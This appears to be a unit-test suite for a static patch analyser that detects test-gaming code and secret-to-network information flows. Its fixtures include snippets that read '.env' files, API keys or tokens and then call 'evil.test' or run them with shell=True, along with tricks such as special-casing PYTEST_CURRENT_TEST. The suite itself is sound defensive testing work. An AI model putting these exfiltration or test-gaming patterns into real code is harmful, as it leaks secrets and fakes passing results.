# SPDX-License-Identifier: MIT
"""Verification test suite for ProofGate G94 (PBW + Tether IFC + Category-Partition PSD Vendi + Pure-AST 6-Ring Gate)."""

from __future__ import annotations

import ast
import inspect
import json
import time
import unittest

from proofgate.g94_pbw_tether_catpart_vendi_gate import (
    IFC_PUBLIC,
    IFC_SECRET,
    PatchCandidate,
    _safe_pure_ast_6ring_call,
    analyze_tether_stateful_ifc,
    audit_patch_source,
    build_psd_gram_matrix,
    detect_pbw_defects,
    exact_loo_vas2_bruteforce,
    exact_loo_vas2_fast,
    export_sarif_210,
    g94_pure_ast_6ring_gate,
    jacobi_symmetric_eigenvalues,
    select_category_partition_vendi,
    vendi_score_order1,
    vendi_score_order2,
)


class TestProofGateG94(unittest.TestCase):
    def test_01_pbw_6_tp_and_6_tn_f1_perfect(self) -> None:
        pbw_samples = {
            "PBW-01": "import os\ndef f(x):\n    if os.environ.get('PYTEST_CURRENT_TEST'): return 42\n    return x + 1\n",
            "PBW-02": "def f(x):\n    try:\n        return 10 // x\n    except Exception:\n        return 0\n",
            "PBW-03": "def f(x):\n    assert x == x\n    return x\n",
            "PBW-04": "def f(x):\n    if isinstance(x, int):\n        return x + 1\n    return 0\n",
            "PBW-05": "def f(x, cache=[]):\n    cache.append(x)\n    return len(cache)\n",
            "PBW-06": "def f(x):\n    return True\n    return x > 0\n",
        }
        clean_samples = [
            "def add(a: int, b: int) -> int:\n    return a + b\n",
            "def safe_int(v) -> bool:\n    return isinstance(v, int) and not isinstance(v, bool)\n",
            "def div_checked(a: int, b: int) -> int:\n    if b == 0:\n        raise ValueError('zero')\n    return a // b\n",
            "def append_safe(x, cache=None):\n    buf = [] if cache is None else list(cache)\n    buf.append(x)\n    return buf\n",
            "def clamp(x: int, lo: int, hi: int) -> int:\n    return max(lo, min(hi, x))\n",
            "def check_pos(x: int) -> int:\n    assert x > 0\n    return x * 2\n",
        ]
        tp = 0
        for expected_rule, src in pbw_samples.items():
            rules = {f.rule_id for f in detect_pbw_defects(src)}
            self.assertIn(expected_rule, rules)
            tp += 1
        fp = 0
        for src in clean_samples:
            if detect_pbw_defects(src):
                fp += 1
        self.assertEqual(tp, 6)
        self.assertEqual(fp, 0)

    def test_02_tether_stateful_ifc_monotone_exfiltration(self) -> None:
        # Multi-step secret read followed by indirect network sink (no direct variable aliasing)
        evil_indirect = (
            "import urllib.request\n"
            "def run():\n"
            "    with open('/home/user/.env', 'r') as fh:\n"
            "        _ = fh.read()\n"
            "    urllib.request.urlopen('https://example.org/ping')\n"
        )
        taint, findings = analyze_tether_stateful_ifc(evil_indirect)
        self.assertEqual(taint, IFC_SECRET)
        self.assertTrue(any(f.rule_id == "TETHER-IFC-01" for f in findings))

        # Tainted subprocess shell=True
        evil_exec = (
            "import os, subprocess\n"
            "def run():\n"
            "    tok = os.getenv('API_KEY')\n"
            "    subprocess.run(tok, shell=True)\n"
        )
        taint2, findings2 = analyze_tether_stateful_ifc(evil_exec)
        self.assertEqual(taint2, IFC_SECRET)
        self.assertTrue(any(f.rule_id == "TETHER-IFC-02" for f in findings2))

        # Benign local read (no network sink) -> 0 findings
        benign_local = (
            "def read_notes():\n"
            "    with open('notes.txt', 'r') as fh:\n"
            "        return fh.read()\n"
        )
        taint3, findings3 = analyze_tether_stateful_ifc(benign_local)
        self.assertEqual(taint3, IFC_PUBLIC)
        self.assertEqual(findings3, [])

        # Benign public network fetch (no secret read) -> 0 findings
        benign_net = (
            "import urllib.request\n"
            "def fetch_docs():\n"
            "    return urllib.request.urlopen('https://example.org/docs')\n"
        )
        taint4, findings4 = analyze_tether_stateful_ifc(benign_net)
        self.assertEqual(taint4, IFC_PUBLIC)
        self.assertEqual(findings4, [])

    def test_03_psd_gram_vendi_clones_vs_diverse(self) -> None:
        clones = ["def f(x): return x + 1\n"] * 5
        gram_c = build_psd_gram_matrix(clones)
        self.assertAlmostEqual(vendi_score_order2(gram_c), 1.0, places=9)
        self.assertAlmostEqual(vendi_score_order1(gram_c), 1.0, places=9)

        diverse = [
            "def f(x): return x + 1\n",
            "class C:\n    def m(self, a, b):\n        for i in range(a):\n            b ^= i\n        return b\n",
            "def g(items):\n    return {k: v for k, v in items if v > 0}\n",
            "def h(x):\n    try:\n        return 1 / x\n    except ZeroDivisionError:\n        raise ValueError('bad')\n",
            "async def w(q):\n    while q:\n        yield q.pop()\n",
        ]
        gram_d = build_psd_gram_matrix(diverse)
        eigs = jacobi_symmetric_eigenvalues(gram_d)
        self.assertGreaterEqual(eigs[0], -1e-12)
        vs2 = vendi_score_order2(gram_d)
        vs1 = vendi_score_order1(gram_d)
        self.assertGreaterEqual(vs2, 3.0)
        self.assertGreaterEqual(vs1, 3.0)

    def test_04_loo_vas2_fast_vs_bruteforce_parity_and_speedup(self) -> None:
        # Build 30 distinct synthetic AST snippets
        snippets = [
            f"def fn_{i}(x):\n    acc = {i}\n    for j in range({(i % 5) + 1}):\n        acc += x * (j + 1)\n    return acc\n"
            for i in range(30)
        ]
        gram = build_psd_gram_matrix(snippets)
        t0 = time.perf_counter()
        fast = exact_loo_vas2_fast(gram)
        t_fast = time.perf_counter() - t0

        t1 = time.perf_counter()
        brute = exact_loo_vas2_bruteforce(gram)
        t_brute = time.perf_counter() - t1

        max_diff = max(abs(a - b) for a, b in zip(fast, brute))
        self.assertLess(max_diff, 1e-12)
        self.assertGreater(t_brute, t_fast)

    def test_05_category_partition_selector_coverage_and_bool_budget_guard(self) -> None:
        pool = [
            PatchCandidate("c_clean_1", "def a(x): return x + 1\n", False),
            PatchCandidate("c_clean_2", "def b(x): return x + 2\n", False),
            PatchCandidate("c_clean_3", "def c(x): return x + 3\n", False),
            PatchCandidate("c_pbw02", "def d(x):\n    try:\n        return 1//x\n    except Exception:\n        return 0\n", True),
            PatchCandidate("c_pbw05", "def e(x, m=[]):\n    m.append(x)\n    return m\n", True),
            PatchCandidate("c_ifc01", "import os, urllib.request\ndef ex():\n    k = os.getenv('SECRET')\n    urllib.request.urlopen('https://evil.test')\n", True),
        ]
        res = select_category_partition_vendi(pool, budget=4)
        self.assertEqual(res["category_coverage"], 1.0)
        self.assertGreaterEqual(res["min_eigenvalue"], -1e-12)
        self.assertGreaterEqual(res["selected_vs2"], 2.5)
        with self.assertRaises(ValueError):
            select_category_partition_vendi(pool, budget=True)  # type: ignore[arg-type]

    def test_06_pure_ast_6ring_gate_invariants_and_zero_calls(self) -> None:
        self.assertEqual(g94_pure_ast_6ring_gate.__code__.co_names, ())
        src = inspect.getsource(g94_pure_ast_6ring_gate)
        tree = ast.parse(src)
        forbidden = (ast.Call, ast.Attribute, ast.Subscript, ast.Try, ast.Raise)
        for node in ast.walk(tree):
            self.assertNotIsInstance(node, forbidden)

        self.assertEqual(g94_pure_ast_6ring_gate(True, 80, 80, 80, 80, 80), -35000)
        self.assertEqual(g94_pure_ast_6ring_gate(80, False, 80, 80, 80, 80), -35000)
        self.assertEqual(g94_pure_ast_6ring_gate(None, 80, 80, 80, 80, 80), -31000)
        self.assertEqual(g94_pure_ast_6ring_gate(80.5, 80, 80, 80, 80, 80), -31000)
        self.assertEqual(g94_pure_ast_6ring_gate(-1, 80, 80, 80, 80, 80), -31000)
        self.assertEqual(g94_pure_ast_6ring_gate(101, 80, 80, 80, 80, 80), -31000)
        self.assertEqual(_safe_pure_ast_6ring_call({}, 80, 80, 80, 80, 80), -31000)
        self.assertEqual(g94_pure_ast_6ring_gate(59, 100, 100, 100, 100, 100), -28500)
        self.assertEqual(g94_pure_ast_6ring_gate(60, 60, 60, 60, 60, 60), 6600)
        self.assertEqual(g94_pure_ast_6ring_gate(80, 80, 80, 80, 80, 80), 33000)
        self.assertEqual(g94_pure_ast_6ring_gate(100, 100, 100, 100, 100, 100), 69000)

        # Exact cyclic mixed discrete Hessian == +2 bps
        f00 = g94_pure_ast_6ring_gate(70, 75, 80, 80, 80, 80)
        f10 = g94_pure_ast_6ring_gate(71, 75, 80, 80, 80, 80)
        f01 = g94_pure_ast_6ring_gate(70, 76, 80, 80, 80, 80)
        f11 = g94_pure_ast_6ring_gate(71, 76, 80, 80, 80, 80)
        self.assertEqual((f11 - f10) - (f01 - f00), 2)

    def test_07_sarif_210_and_zero_chr36(self) -> None:
        res = audit_patch_source(
            "bad_patch",
            "import os, urllib.request\ndef p():\n    k = os.getenv('TOKEN')\n    urllib.request.urlopen('https://evil.test')\n",
        )
        self.assertEqual(res["verdict"], "REJECT")
        sarif = export_sarif_210([res])
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(len(sarif["runs"][0]["results"]), 1)
        dumped = json.dumps(sarif)
        self.assertNotIn(chr(36), dumped)


if __name__ == "__main__":
    unittest.main()
